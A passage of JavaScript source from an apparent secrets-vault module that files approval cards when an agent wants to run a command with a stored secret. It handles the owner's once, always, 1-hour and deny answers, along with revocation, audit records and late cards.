    const gives = (x, k, h) => x.principal === f.principal && Array.isArray(x.entries) && x.entries.map(String).includes(k) && !!x.windowFor === !!f.windowFor && (!!f.windowFor || (h == null ? x.scopeCmd === f.scopeCmd : scopesOf(x).includes(h)));
    for (const k of f.entries.map(String)) {
      let p = null; try { p = useGrants.publicFor(k); } catch { p = null; } if (!p || p.unknown) return null;
      const m = (p.to || []).find((x) => x && x.principal === f.principal);
      for (const h of want) { const sc = scopeIn(m, f, h); if (!sc || ![f, ...later].some((x) => gives(x, k, h) && endAt(x) === endAt(sc))) return false; }
    }
    return true;
  }
  /** a card whose right is kept ends as it was pressed; where that was taken back or cut short while the card was still open, its record says so at once */
  function endKept(todoId, by, fact) {
    endItem(todoId, by, fact);
    const says = saysNow(fact);
    if ((says === 'gone' || says === 'replaced') && userTodos && typeof userTodos.noteFact === 'function') { try { userTodos.noteFact(todoId, { endedAt: now(), endedBy: says === 'replaced' ? 'replaced' : 'revoked' }); } catch { } }
  }
  const lostFact = (fact, what) => ({ ...(fact && fact.decidedBy ? { decidedBy: fact.decidedBy, decidedAt: fact.decidedAt } : {}), notKept: what });
  /** B-574d (主开发 r17816): THE RUN GOES AT THE PRESS, and no agent waits for a slow storage. What waits for the disk is the standing half alone, and the card's end with it. Not saved: the card ends as allowed this time and says so in
   *  one sentence; it never opens a second time for a run that has gone. `stands` = what follows from a right that is kept (its audit line, the older cards it moves) → a promise of the press's answer */
  function goesNow(q, so, { fact, said, what, by, stands }) {
    const lg = lockGen, kept = so.landed.then((r) => r === 'kept'), stillOn = () => lockGen === lg && so.stays() && saysNow(fact) === 'held';   // (an entry that was switched off meanwhile took back what its runs remember, and nothing of that comes again)
    savingOn(q, ACTION_TYPE, { as: 'always', fact });
    letGo(q, 'always');
    log(`${convWord(q)}: the run card for \`${q.head}\` always (its standing half is on its way to the disk)`);
    try { q.resolve({ outcome: 'always', askId: q.askId, ...(fact.windowFor ? { window: true } : {}), kept: kept.then((ok) => ok && stillOn()) }); } catch { }
    return kept.then((ok) => {
      if (ok) { stands(stillOn()); endKept(q.todoId, 'always', fact); return said; }
      audit('vault-run-not-kept', { by: String(by).slice(0, 40), conv: q.conv, shapeId: shapeIdOf(q.key), asked: what });
      endItem(q.todoId, 'allowed', lostFact(fact, what));
      log(`${convWord(q)}: the standing half of the run card for \`${q.head}\` did not reach the disk: allowed this time`);
      return { ok: true, outcome: 'allowed', notKept: what };
    });
  }
  function ask({ caller, run, shape, key, exactKey = null, exactParts = null, detail, facts = null, signal, always = null, command = null, plan = null, window = false }) {
    if (asks.size) askersRun([...asks.values()]);   // row B-0b2c: a card still in its minute is the conversation's own under the id it has by now: it is not asked twice
    const pair = pairOf(caller.conversationId, key);
    if (byPair.has(pair) && asks.has(byPair.get(pair))) return Promise.resolve({ outcome: 'pending', askId: byPair.get(pair) });
    if (signal && signal.aborted) return Promise.resolve({ outcome: 'gone', askId: null });
    return new Promise((resolve) => {
      const askId = randomBytes(16).toString('hex');
      const who = String(caller.name || caller.sessionKey || caller.conversationId).slice(0, 80);
      const tpls = (run.files || []).filter((f) => f.template != null && typeof f.text === 'string');   // round 17 (item 1): the template(s) the card renders IN FULL — their hash + byte count ride the «always» row for lane vault-use-grants (matching stays byte-exact via the shape key, which carries the template text)
      const templateHash = tpls.length ? crypto.createHash('sha256').update(JSON.stringify(tpls.map((f) => [f.name, f.text]))).digest('hex') : null;
      const templateBytes = tpls.length ? tpls.reduce((n, f) => n + Buffer.byteLength(f.text, 'utf8'), 0) : null;
      const q = { askId, pair, scope: scopeOf(caller), conv: caller.conversationId, sessionKey: caller.sessionKey, who, key, exactKey, exactParts, always: always == null ? !!shape.always : !!always, detail, entries: run.refs.map((r) => r.id), head: cmdText(run.argv).slice(0, 80), facts, askedAt: now(), todoId: null, timer: null, resolve, templateHash, templateBytes, hosts: VR.destinationsOf(shape).hosts.slice(), tool: shape.name || null, command: command || null, plan, window: !!window };   /* r13035: `facts` is named once, above */   // r7: `window` — the card offers «Allow for 1 hour» (no hosts «Always» here)   // r4 (B): `plan` = the card's words around its change lines + their signature (the press compares), `facts` what it drew   // hosts: lane vault-use-grants («Always» = a grant for the run's DESTINATIONS — round 2 BLOCKER); tool: round 3 (item 5) scopes a wildcard default to its CLI
      asks.set(askId, q); byPair.set(pair, askId);
      if (userTodos) {
        try {
          const it = userTodos.add(caller.sessionKey || 'vault', {
            origin: 'vault', urgency: 'urgent', kind: 'action', by: 'agent', sessionName: who, expiresAt: q.askedAt + VR.ASK_TTL_MS,
            text: `${who} wants to run a command with a stored secret`,
            detail,   // THE WHOLE RUN as the owner approves it — the command (references, never a value), the secrets, how, the hosts, the folder
            i18n: { text: { key: '{who} wants to run a command with a stored secret', params: { who } } },   // round 6 (MINOR item 3): the whole run detail stays a plain string (its lines are mostly dynamic — command, hosts, folder); the client localizes each line through t(), so the fixed «Always» switch line (zh + ja below) shows in the owner's language
            action: { type: 'vault-run-ask', askId, always: q.always || !!q.command, ...(q.command && !q.always ? { command: true } : {}), ...(q.window ? { window: true } : {}), tool: String(shape.name || '').slice(0, 40) },   // r7: `window` — «Allow for 1 hour» (a late card drops it)   // = ACTION_TYPE (spelled for the approval census's grep); lane vault-standing-request: `command` — its «Always» is «Always (this command)» (a standing grant on the command shape: no host can be read)
            ...(facts ? { facts } : {}),   // lane vault-agent-own r20: the structured card (lane wake-approve-card's user-todos.js keeps `facts` and renders it with t() keys; this tree's store drops it until then, and the record keeps today's `detail`)
          });
          q.todoId = it && it.id;
        } catch (e) {
          asks.delete(askId); byPair.delete(pair);
          log(`${caller.conversationId || caller.sessionKey || 'a conversation'}: the run card could not be filed in For you: ${e.message}`);
          resolve({ outcome: 'unfiled', askId: null });
          return;
        }
      }
      q.timer = timers.set(() => goLate(q), VR.ASK_TTL_MS);   // lane vault-agent-own r20b (the owner's ruling A): at 60 s the COMMAND is refused ask_expired, but the CARD stays as `late` for 24 h — a late «allow once» still counts
      q.timer?.unref?.();
      if (signal && typeof signal.addEventListener === 'function') signal.addEventListener('abort', () => settle(q, 'gone', 'gone'), { once: true });
    });
  }
  /** A PERSON's answer (src/routes/vault.js: people only; «always» needs this page's 验证是你 window — `reauthed`). */
  function answer(askId, { answer: a, ttl = VR.ALWAYS_DEFAULT, reauthed = false, by = 'user', person = false, to = null } = {}) {   // `to` (row B-5418): (the conversation that asked) => whom «Always» lets use it (src/server/team-facts.js answerTo)
    const id = String(askId || '');
    const q = asks.get(id);
    const mark = () => (person ? { decidedBy: 'person', decidedAt: now() } : null);   // r3: the person verdict's mark (the route's `person`)
    if (!q) { const lq = lateAsks.get(id); if (lq) return answerLate(lq, { answer: a, reauthed, by }); return { ok: false, code: settled.get(id) === 'expired' ? 'ask_expired' : settled.has(id) ? 'ask_settled' : 'ask_unknown' }; }
    if (now() - q.askedAt >= VR.ASK_TTL_MS) { goLate(q); const lq = lateAsks.get(id); if (lq) return answerLate(lq, { answer: a, reauthed, by }); return { ok: false, code: 'ask_expired' }; }   // lane vault-agent-own r20b: a live card answered in the 60 s→go-late race is answered as the late card it just became
    if (!['once', 'always', 'deny', 'window'].includes(a)) return { ok: false, code: 'bad_answer' };
    if (a === 'deny') { settle(q, 'denied', 'answered', mark()); return { ok: true, outcome: 'denied' }; }
    if (a === 'window') return answerWindow(q, { reauthed, by, mark });   // r7: «Allow for 1 hour»   // `outcome` (the route lays the vault's facts — its `state` — over the answer)
    if (a === 'always' && !q.always && !q.command) return { ok: false, code: 'always_not_offered' };
    const byCommand = a === 'always' && !!q.command && !q.always;   // lane vault-standing-request: «Always (this command)» — the command shape, no end, until the owner takes it back
    if (a === 'always' && !Object.prototype.hasOwnProperty.call(VR.ALWAYS_TTLS, ttl)) return { ok: false, code: 'bad_answer' };
    if (a === 'always' && !reauthed) return { ok: false, code: 'reveal_needs_password' };
    if (vaultState() !== 'unlocked') { settle(q, 'vault_locked'); return { ok: false, code: 'vault_locked' }; }
    // THE BELT (approval census b): an allow is for what the owner was SHOWN — the item still open, still this ask's, its detail the very text
    if (q.todoId && userTodos && typeof userTodos.get === 'function') {
      let it = null; try { it = userTodos.get(q.todoId); } catch { }
      const shown = !!(it && it.status === 'open' && it.action && it.action.type === ACTION_TYPE && it.action.askId === q.askId && String(it.detail || '') === q.detail);
      if (!shown) { settle(q, 'changed', 'item-changed'); return { ok: false, code: 'ask_changed' }; }
    }
    if (!askerRuns(q)) { settle(q, 'denied', 'gone'); return { ok: false, code: 'conversation_gone' }; }
    let held = null, so = null, stands = () => { };   // B-a14b's last remainder (r1834): the member this «Always» wrote into the use-grants store's row — its record names it   // B-574d: `stands` = what follows from the row that is kept
    if (a === 'always' && useGrants) {
      // lane vault-use-grants: «Always» = A STANDING APPROVAL — THIS conversation × THESE hosts × the TTL, one vault-use member per
      // entry of the run (added, or WIDENED to this run's hosts) through the ONE writer; the Vault window lists it, ✕ takes it back.
      // The switch flips in the SAME act (r5 item 3: a vault-use member stands only when the switch is ON), carrying `keepPaused`
      // (round 7 item 2: a PRESS opens it — only this card's member is resumed, so the grants the owner paused stay paused).
      const ms = VR.ALWAYS_TTLS[ttl], until = byCommand ? null : ms == null ? null : now() + ms;
      if (!q.hosts.length && !byCommand) return { ok: false, code: 'always_not_offered' };
      // round 7/9 (MAJOR item 3): «Always» is ALL-OR-NOTHING across the card's entries — judged first, snapshot, restore on a
      // partial failure (standOpen). lane vault-standing-request: «Always (this command)» writes the COMMAND SHAPE (no host can
      // be read) with no end; either way the member says it came from a card.
      const write = byCommand ? { commands: [q.command], until: null, source: 'card' } : { hosts: q.hosts, until, tool: q.tool, source: 'card' };
      const whom = whomOf(q.conv, q.who, to); if (!whom.ok) return whom;   // who leads its team moved since the card was drawn: nothing is written, the card stays
      // r4 (B — the acceptance P1: two live cards drawn while nothing was held, both «Always» ⇒ the second replaced the first
      // unnamed): THE CARD SAYS WHAT THE ROW WILL BE, AT THE PRESS — this very write's change NOW (every entry) against the words
      // the card was drawn with; another ⇒ nothing is written, the card is drawn again and the owner answers again
      if (q.plan && q.plan.sig != null) { const nowChanges = changesOf(q.conv, q.entries, write, whom); if (changeSigOf(nowChanges) !== q.plan.sig) return redrawRun(q, { always: nowChanges, ms: byCommand ? null : ms == null ? null : ms }); }
      so = TRAIL.saying({ ask: q.todoId, how: 'card' }, () => standOpen(q.entries, holderOf(whom), write, by));   // r4: each scope it names is added, or replaced when held with another end / ended (the card said so) — no other scope moves
      if (!so.ok && so.judged) { settle(q, 'denied', so.why); return so.judged; }
      { const h = heldIn(so); if (h) return h; }   // 主开发 r3147 (2): the hold, by code or cause ⇒ the card stays open to press again (never «denied»)
      if (!so.ok) { settle(q, 'denied', so.code); return { ok: false, code: so.code, ...(so.failed ? { failed: so.failed } : {}) }; }
      const madeGrants = so.grants;
      held = so.claim;   // (r1834) the row's own until — ONE value, never a second now() — its member, the entries it WROTE and its own scopes (the store's own spelling)
      const changes = so.changes;
      stands = () => {
      try { for (const e of held.entries) alwaysTakenBack(String(e), 'revoked', held.principal); } catch { }   // (r1834's reads) a second press may move an earlier card's end on these scopes: that card says «replaced»
      audit('vault-run-always', { by: String(by).slice(0, 40), conv: q.conv, shapeId: shapeIdOf(q.key), ttl: byCommand ? 'forever' : ttl, until, grants: madeGrants, ...(byCommand ? { command: VUG.commandWords(q.command) } : { hosts: q.hosts }), changes: auditChangesOf(changes) });   // r4 (D): what it added, replaced and ended
      };
    } else if (a === 'always') {
      const ms = VR.ALWAYS_TTLS[ttl], until = ms == null ? null : now() + ms;
      // r6: the «always» row remembers its card's record (`todoId`) — its END is written there (a switch OFF, a lock, its time)
      if (ttl === '8h') { const g = { until, at: now(), entries: q.entries, todoId: q.todoId || null }; shortAlways.set(q.pair, g); armGrantEnd(`always\n${q.pair}`, g, () => { if (shortAlways.get(q.pair) === g) shortAlways.delete(q.pair); }); }
      else {
        const o = ownerLoad(); if (o.held) return o.held;   // 主开发 r3147 (1): THE ONE DOOR — held ⇒ the card stays open
        const d = o.d;
        if (!d) { settle(q, 'vault_locked'); return { ok: false, code: 'vault_locked' }; }
        const r = save({ runnable: d.runnable, always: [...d.always.filter((x) => !(x.conv === q.conv && x.key === q.key)), { conv: q.conv, key: q.key, until, entries: q.entries, at: now(), by: String(by).slice(0, 40), ...(q.templateHash ? { templateHash: q.templateHash, templateBytes: q.templateBytes } : {}), ...(q.todoId ? { todoId: q.todoId } : {}) }] });
        { const h = heldIn(r); if (h) return h; }   // 主开发 r3147 (2): held ⇒ the card stays open
        if (!r.ok) { settle(q, 'denied', r.code); return r; }
        heard(q.entries);
      }
      audit('vault-run-always', { by: String(by).slice(0, 40), conv: q.conv, shapeId: shapeIdOf(q.key), ttl, until });
    }
    const seenNow = () => seen.set(q.pair, { at: now(), entries: q.entries });
    // r6: an «always» record carries its grant's facts (`alwaysFor` = the ttl, `until`) — its card follows the grant's life
    const fact = a === 'always' ? { ...(mark() || {}), alwaysFor: byCommand ? 'forever' : ttl, until: held ? held.until : byCommand || VR.ALWAYS_TTLS[ttl] == null ? null : now() + VR.ALWAYS_TTLS[ttl], ...(held ? { principal: held.principal, entries: held.entries, ...(held.scopeHosts ? { scopeHosts: held.scopeHosts } : {}), ...(held.scopeCmd ? { scopeCmd: held.scopeCmd } : {}) } : {}), ...(byCommand ? { command: true } : {}) } : mark();
    const said = { ok: true, outcome: a === 'always' ? 'always' : 'allowed', ...(a === 'always' ? { ttl: byCommand ? 'forever' : ttl } : {}), ...(byCommand ? { command: VUG.commandWords(q.command) } : {}) };
    if (so && so.landed) return goesNow(q, so, { fact, said, what: 'always', by, stands: (still) => { stands(); if (still) seenNow(); } });
    stands(); seenNow();
    settle(q, a === 'always' ? 'always' : 'allowed', 'answered', fact);
    return said;
  }
  /** r7 (the owner's ruling, 2026-10-31): «ALLOW FOR 1 HOUR» — the WINDOW scope (src/vault-use-grant.js: any run, any shape,
   *  any destination) on THIS conversation's member of EACH entry of the run, until the press + WINDOW_MS, through the ONE
   *  writer's all-or-nothing road (standOpen: judged first, snapshot, the switch flipped in the same act, only this member
   *  resumed, a partial failure restored raw). Offered only where the card has no hosts «Always» (`q.window`), never on a late
   *  card (answerLate refuses it). The press needs 验证是你 (`reauthed`: it writes a standing grant, as «Always» does). r4's law
   *  first: the card's change signature for THIS write against the one it was drawn with — another ⇒ nothing is written, the
   *  card is drawn again. The record carries `windowFor: '1h'` + `until` (its tail: «allowed this conversation for 1 hour ·
   *  until HH:MM · take it back in the Vault window»).
   *  r9 (主开发's acceptance of r8, MAJOR B): THE PRESS WRITES NOTHING BUT THE WINDOW — no `seen` mark, no host pass (run()
   *  keeps the card's away hosts for THIS run only on a window press), no template memory: every later run inside the hour
   *  is a window use (one notice), and its end asks again.
   *  r8 (主开发's acceptance of r7): the press writes NO `seen` mark (MAJOR 1 — on a local instance it let the approved command
   *  run by 'seen' with no notice, and with no card after the hour until the lock: the window IS the memory, its end the law);
   *  the record names the conversation and the entries (`principal`, `entries` — a ✕ in the Vault window tells it); the row's
   *  ended windows are pruned at the hour's end (`pruneWindows`, an unref'd timer — a restart or a lock leaves it to the next
   *  write of the row); the belt also reads the item's `facts.window` — no words filed, no press (MINOR 3). */
  function answerWindow(q, { reauthed = false, by = 'user', mark = () => null } = {}) {
    if (!q.window || !useGrants) return { ok: false, code: 'window_not_offered' };
    if (!reauthed) return { ok: false, code: 'reveal_needs_password' };
    if (vaultState() !== 'unlocked') { settle(q, 'vault_locked'); return { ok: false, code: 'vault_locked' }; }
    if (q.todoId && userTodos && typeof userTodos.get === 'function') {   // THE BELT (approval census b): the item still open, still this ask's, its detail the very text shown
      let it = null; try { it = userTodos.get(q.todoId); } catch { }
      const shown = !!(it && it.status === 'open' && it.action && it.action.type === ACTION_TYPE && it.action.askId === q.askId && String(it.detail || '') === q.detail);
      if (!shown) { settle(q, 'changed', 'item-changed'); return { ok: false, code: 'ask_changed' }; }
      if (!(it.facts && typeof it.facts === 'object' && it.facts.window && it.facts.window.offered === true)) return { ok: false, code: 'window_not_offered' };   // r8: its words were not filed (the store dropped the facts) — the card never showed what it writes
    }
    if (!askerRuns(q)) { settle(q, 'denied', 'gone'); return { ok: false, code: 'conversation_gone' }; }
    const until = now() + VUG.WINDOW_MS;
    const write = { window: until, source: 'card' };
    if (q.plan && q.plan.wsig != null) { const nowChanges = changesOf(q.conv, q.entries, write); if (changeSigOf(nowChanges) !== q.plan.wsig) return redrawRun(q, { window: nowChanges }); }
    const so = TRAIL.saying({ ask: q.todoId, how: 'card' }, () => standOpen(q.entries, { kind: 'conversation', key: q.conv, name: q.who }, write, by));
    if (!so.ok && so.judged) { settle(q, 'denied', so.why); return so.judged; }
    { const h = heldIn(so); if (h) return h; }   // 主开发 r3147 (2): the hold, by code or cause ⇒ the card stays open to press again (never «denied»)
    if (!so.ok) { settle(q, 'denied', so.code); return { ok: false, code: so.code, ...(so.failed ? { failed: so.failed } : {}) }; }
    const wline = () => audit('vault-run-window', { by: String(by).slice(0, 40), conv: q.conv, shapeId: shapeIdOf(q.key), until, grants: so.grants, changes: auditChangesOf(so.changes) });
    // r8 (MAJOR 1): NO `seen` mark — every later run of this very command inside the hour is a window use (one notice), and
    // after it the card asks again, on a local instance as on a cluster
    const pk = GM.principalKey(GM.bareOf({ kind: 'conversation', key: q.conv }));
    const fact = { ...(mark() || {}), windowFor: '1h', until, principal: pk, entries: q.entries.slice() }, said = { ok: true, outcome: 'window', until };
    const ids = q.entries.slice();
    const stands = () => {
      wline();
      const pt = timers.set(() => { for (const id of ids) { try { useGrants.pruneWindows(id); } catch { } } }, Math.max(0, until - now()) + 1000);   // r8 (MINOR 5): the hour's end prunes it
      try { pt && pt.unref && pt.unref(); } catch { }
    };
    if (so.landed) return goesNow(q, so, { fact, said, what: 'window', by, stands });
    stands();
    settle(q, 'always', 'answered', fact);
    return said;
  }
  /** r8 (主开发's acceptance of r7, MINOR 4 — «nothing ends just the window early»: the member chip's ✕ took every scope with
   *  it): TAKE BACK from the Vault window (src/routes/vault.js, people only — a narrowing, a click) — a member (its chip's ✕)
   *  or ONLY its 1-hour window (`scope: 'window'`, the window's own ✕: its host and command scopes stay), through the ONE
   *  writer. A LIVE window taken back is told to the record of the press that gave it («… · revoked HH:MM»), once no entry
   *  that press named still holds it. → the writer's answer (+ `told`: the records told). */
  function takeBack({ id = '', principal = '', scope = null, by = 'user' } = {}) {
    if (!useGrants) return { ok: false, code: 'no_use_grants' };
    const pk = String(principal || '');
    const r = scope === 'window' ? useGrants.revokeWindow(String(id), pk, { by }) : useGrants.revoke(String(id), pk, { by });
    const until = r && r.ok ? Number(scope === 'window' ? r.until : r.window) : 0;
    let toldA = 0; if (r && r.ok && scope !== 'window') { try { toldA = alwaysTakenBack(String(id), 'revoked', pk); } catch { } }   // (r1834) a ✕ of a member an «Always» card wrote: that card says «revoked»
    if (until > 0) return { ...r, told: windowTakenBack(pk, until) + toldA };
    return toldA ? { ...r, told: toldA } : r;
  }
  /** r9 (主开发's acceptance of r8, MINOR D): THE OWNER'S SAVE of «谁可以用…» (src/routes/vault.js) through the ONE writer — a
   *  member it leaves out that held a LIVE window takes that window back, and the press's record is told as on both ✕ roads
   *  («… · revoked HH:MM»). → the writer's answer (+ `told`). r10: `removeExcept` — the exceptions the Save names as taken away
   *  (the writer refuses one left out unnamed, `except_unnamed`). */
  function saveRow(id, { to = [], except = [], removeExcept = [], rev } = {}, { by = 'user', reauthed = false } = {}) {
    if (!useGrants) return { ok: false, code: 'no_use_grants' };
    // B-f212's remainder (the read): a Save that names members for an entry the vault no longer holds is refused by name, nothing
    // written — a row left for a deleted entry would wait for the next one stored under that name (setRunnable's own rule for an
    // ON); taking every member out stays a click on any entry
    const sref = VI.parseRef(String(id || ''));
    if (vaultState() === 'unlocked' && Array.isArray(to) && to.length && !(sref && rowOf(sref))) return named('entry_unknown');
    const wrote = useGrants.setRow(String(id), { to, except, removeExcept, ...(rev !== undefined ? { rev } : {}) }, { by, reauthed });   // B-f212's remainder: the page's stamp, judged by the writer
    let r = wrote; try { const row = wrote && wrote.use && sref && VR.agentScopeOf(sref) ? rowOf(sref) : null; if (row) r = { ...wrote, use: idleMarked(wrote.use, sref, row) }; } catch { }   // (the open dialog draws the row it answers; one that landed is answered as landed)
    let told = 0;
    if (r && r.ok) for (const g of r.windowsGone || []) told += windowTakenBack(String(g.principal), Number(g.until));
    if (r && r.ok) { try { told += alwaysTakenBack(String(id)); } catch { } }   // (r1834) a Save that leaves out a scope an «Always» card wrote: «revoked»; one that moves its end: «replaced»
    return told ? { ...r, told } : r;
  }
  // B-a14b's last remainder (r1834 + its reads): WHAT THE USE-GRANTS STORE's OWN ROW SAYS of the grant an «Always» card wrote —
  // judged by EVERY scope its press wrote (each entry it named × each of its hosts, or its one command) on its principal: 'held'
  // (all listed with the card's own end), 'replaced' (all listed, some end moved: a Save, a second press, a standing Allow),
  // 'gone' (any missing: a ✕, a Save that left one out, the entry deleted). The card is the record of ITS press: it says «always
  // allowed» only while the row says the same (r1848: never more than the row). publicFor lists members while the vault is
  // locked too («unverified»). 'memory': no store — the card's grant was the door's memory (shortAlways: a restart ended it).
  // A card that names no scope (pressed before this), or a row that cannot be read, is no news: 'held'. `rows`: one read a row
  // per pass. While its members cannot be checked (the vault is locked, as at every start, or the row waits undecided) the row is
  // read as it lies: what is not there is in no checked row either, so 'gone' and 'replaced' hold, and 'held' says no more than that
  /** the scopes that `f` names, as scopeIn finds them: its window, else each host and, null, its one command */
  const scopesOf = (f) => (f.windowFor ? [null] : [...(Array.isArray(f.scopeHosts) ? f.scopeHosts.map(String) : []), ...(typeof f.scopeCmd === 'string' ? [null] : [])]);
  /** a member's scope that `f` names: its window, its host `h`, or its one command */
  function scopeIn(m, f, h) { return (m && Array.isArray(m.scopes) ? m.scopes : []).find((x) => { try { return !!x && (f.windowFor ? x.kind === 'window' : h != null ? x.kind === 'host' && String(x.host) === h : x.kind === 'command' && !!x.command && GM.commandKeyOf(x.command) === f.scopeCmd); } catch { return false; } }); }
  function rowSays(f, rows = null) {
    if (!useGrants || typeof useGrants.publicFor !== 'function') return 'memory';
    if (!f || typeof f.principal !== 'string' || !Array.isArray(f.entries) || !(Array.isArray(f.scopeHosts) || typeof f.scopeCmd === 'string')) return 'held';
    // (the fourth read) EVERY scope the press wrote — each entry it named × each of its hosts (or its one command): all listed with
    // the card's own end ⇒ 'held'; any missing ⇒ 'gone' (taken back, in part or whole: its command no longer runs as pressed);
    // all listed, some end moved EARLIER ⇒ 'replaced' (r2175 (1): an end moved LATER — the owner's Save, a second press, a standing
    // Allow — still admits every run the card said: the card keeps «always allowed»)
    const want = scopesOf(f);
    let moved = 0, missing = 0;
    for (const id of f.entries.slice(0, 64)) {
      const k = String(id);
      let p = rows && rows.has(k) ? rows.get(k) : undefined;
      if (p === undefined) { try { p = useGrants.publicFor(k); } catch { p = null; } if (rows) rows.set(k, p); }
      if (!p || p.unknown) return 'held';   // a row that cannot be read says nothing — never an end from it
      const m = Array.isArray(p.to) ? p.to.find((x) => x && x.principal === f.principal) : null;
      for (const h of want.slice(0, 64)) {
        const sc = scopeIn(m, f, h);
        if (!sc) missing++; else { const e = sc.until == null ? Infinity : Number(sc.until), c = f.until == null ? Infinity : Number(f.until); if (e < c) moved++; }   // r2175 (1): only an end moved EARLIER is «replaced» — one moved LATER still admits every run the card said (it keeps «always allowed»)
      }
    }
    return missing ? 'gone' : moved ? 'replaced' : 'held';
  }
  // (r1834) each live «Always» card naming the entry whose grant the row no longer says as pressed (rowSays) is TOLD: «replaced» (its end moved) or `word` («revoked»: a ✕ — that principal's cards only — or a Save that left it
  // out; «deleted»: the entry deleted, r1825's word — then the 1-hour cards naming it too, once no entry they named holds their
  // window). A card past its until ended by its time (left as it reads). While For you is held unread its list is empty: nothing
  // is told (as the 1-hour window's road)
  // r2175 (2): the paste door's delete that FAILED after it dropped the entry's use-grants row — the row is gone, so the cards it
  // held are told (a read of the row: safe either way — a card the row still says stays as it reads). r2230 (1): its 1-hour cards
  // too — the row took their window with it (this door refuses their runs), so a card none of whose entries still holds its window
  // reads ended at once, never «allowed» to its hour's end. r2230 (4): named for what happened (src/lib/vault-use-row.js's
  // rowChanged is the dialog's own)
  function useRowDropped(id) { try { return alwaysTakenBack(String(id || ''), 'revoked', null, { windows: true }); } catch { return 0; } }
  function alwaysTakenBack(id, word = 'revoked', pk = null, { windows = word === 'deleted' } = {}) {
    if (!useGrants || !userTodos || typeof userTodos.resolvedOf !== 'function' || typeof userTodos.noteFact !== 'function') return 0;
    let n = 0;
    const rows = new Map();
    for (const it of userTodos.resolvedOf(ACTION_TYPE)) {
      const f = it.resolvedFact && typeof it.resolvedFact === 'object' ? it.resolvedFact : {};
      if (it.resolvedBy !== 'always' || f.endedAt || typeof f.principal !== 'string' || (pk != null && f.principal !== pk) || !Array.isArray(f.entries) || !f.entries.includes(id) || (f.until != null && Number(f.until) <= now())) continue;
      let says;
      // a 1-hour card: held while an entry it named still holds its window. While the vault is LOCKED no window can be read
      // (windowOf reads no members): the entry whose row went holds none, any other is no news (r2230's read: never «revoked» over
      // a window that still admits once unlocked)
      if (f.windowFor) { if (!windows) continue; says = f.entries.some((e) => { try { return vaultState() !== 'unlocked' ? String(e) !== id : useGrants.windowOf(String(e), f.principal) === Number(f.until); } catch { return true; } }) ? 'held' : 'gone'; }
      else says = rowSays(f, rows);
      if (says === 'held' || says === 'memory') continue;   // another entry of that press still says it, or this one does
      try { if (userTodos.noteFact(it.id, { endedAt: now(), endedBy: says === 'replaced' ? 'replaced' : word })) n++; } catch { }
    }
    return n;
  }
  function windowTakenBack(pk, until) {
    if (!userTodos || typeof userTodos.resolvedOf !== 'function' || typeof userTodos.noteFact !== 'function') return 0;
    let n = 0;
    for (const it of userTodos.resolvedOf(ACTION_TYPE)) {
      const f = it.resolvedFact && typeof it.resolvedFact === 'object' ? it.resolvedFact : {};
      if (f.windowFor !== '1h' || Number(f.until) !== until || f.principal !== pk || f.endedAt) continue;
      if ((Array.isArray(f.entries) ? f.entries : []).some((e) => { try { return useGrants.windowOf(String(e), pk) === until; } catch { return false; } })) continue;   // another entry of that press still holds it
      try { if (userTodos.noteFact(it.id, { endedAt: now(), endedBy: 'revoked' })) n++; } catch { }
    }
    return n;
  }
  /** r7: ONE notice per run the 1-hour window let through — on every open client (serverNotice: a toast + the notification
   *  history; a key UNIQUE per use — the road de-dupes by key per boot, so a reused key would silence the second use), level 1,
   *  worded on each device (`i18n`). Nothing is filed in For you. No client connected ⇒ the run still went (its audit + use
   *  lines are written); the notice is lost — said in the log. */
  // B-ae8c unit 4 (主开发 r12447): the journal says the conversation by its own id or key (`conv`, handed by the run's caller) — the
  // notice's words keep `who`
  function sayWindowUse(w, receipt, conv = null) {
    const key = w.where ? WINDOW_USE_NOTICE : WINDOW_USE_NOTICE_UNKNOWN;
    const params = { who: w.who, entry: w.entry, left: w.left, program: w.program, ...(w.where ? { where: w.where } : {}) };
    let n = 0;
    try { n = Number(notice(`vault-window-use:${receipt}`, fill({ key, params }), { level: 1, i18n: { key, params } })) || 0; } catch { n = 0; }
    if (!n) log(`${conv || 'a conversation'}: a run under the 1-hour approval (${receipt}) — no client was connected, so its notice was not shown (its use line and the row's «used N×» stay)`);
    return n;
  }
  // THE ITEM AND THE ASK ARE ONE STATE: the item leaving 'open' by another door settles the ask refused; a reopen of an ask that is over goes back to done
  if (userTodos && typeof userTodos.onStatus === 'function') {
    userTodos.onStatus((it, { status, by }) => {
      if (!it || !it.action || (it.action.type !== ACTION_TYPE && it.action.type !== REQUEST_TYPE)) return;
      const req = it.action.type === REQUEST_TYPE;
      const q = (req ? requests : asks).get(String(it.action.askId || ''));
      if (status === 'open') { if (!q) { try { userTodos.setStatus(it.id, 'done', 'ask-over'); } catch { } } return; }
      if (req) { if (q && q.todoId === it.id) settleRequest(q, 'denied', `item-${String(status)}-by-${String(by || 'user')}`); return; }   // a request's card closed elsewhere = not granted
      if (!q || q.todoId !== it.id) { const lq = lateAsks.get(String(it.action.askId || '')); if (lq && lq.todoId === it.id) removeLate(lq, null); return; }   // lane vault-agent-own r20b: a late card closed elsewhere — drop the in-memory late ask (the store already settled the item)
      settle(q, by === 'expired' ? 'expired' : 'denied', by === 'expired' ? 'timeout' : `item-${String(status)}-by-${String(by || 'user')}`);
    });
  }
  // ── LATE CARDS (lane vault-agent-own r20b; the owner's ruling A: a late «allow once» still counts) ──
  // round 23 (MAJOR): the record the client reads — resolvedBy = the OUTCOME word ('allowed'+late / 'denied' / 'expired' / 'vault_locked'),
  // resolvedFact { late:true, decidedBy:'person' when a person answered (allow/deny) else null (the vault's 24 h / a lock) }. wake-approve-card
  // 2a5e9ce8 keys `by === 'allowed' && fact.late ? 'allowed:late' : by` and shows the person stamp only when decidedBy === 'person'.
  function lateItemFact(by) { const person = !!by && by !== 'vault' && by !== 'system'; return { late: true, decidedBy: person ? 'person' : null, decidedAt: now(), ...(person ? { by: String(by).slice(0, 40) } : {}) }; }
  function reshapeLate(todoId, askId, { lateAt, shapeId, until }) {
    if (!(todoId && userTodos && typeof userTodos.reshapeItems === 'function')) return;
    try { userTodos.reshapeItems((it) => { if (it.id !== todoId || !it.action || it.action.type !== ACTION_TYPE || it.action.askId !== askId) return false; if (!(it.status === 'open' || it.resolvedBy === 'expired')) return false; it.status = 'open'; it.resolvedAt = null; it.resolvedBy = null; const { window: _w, ...act } = it.action; it.action = { ...act, late: true, lateAt, shapeId }; it.expiresAt = until; return true; }); } catch { }   // the item stays OPEN as a late card; it reclaims itself if a store-expiry sweep settled it in the 60 s race (never an owner dismissal — that settled the q and cleared this timer first)
  }
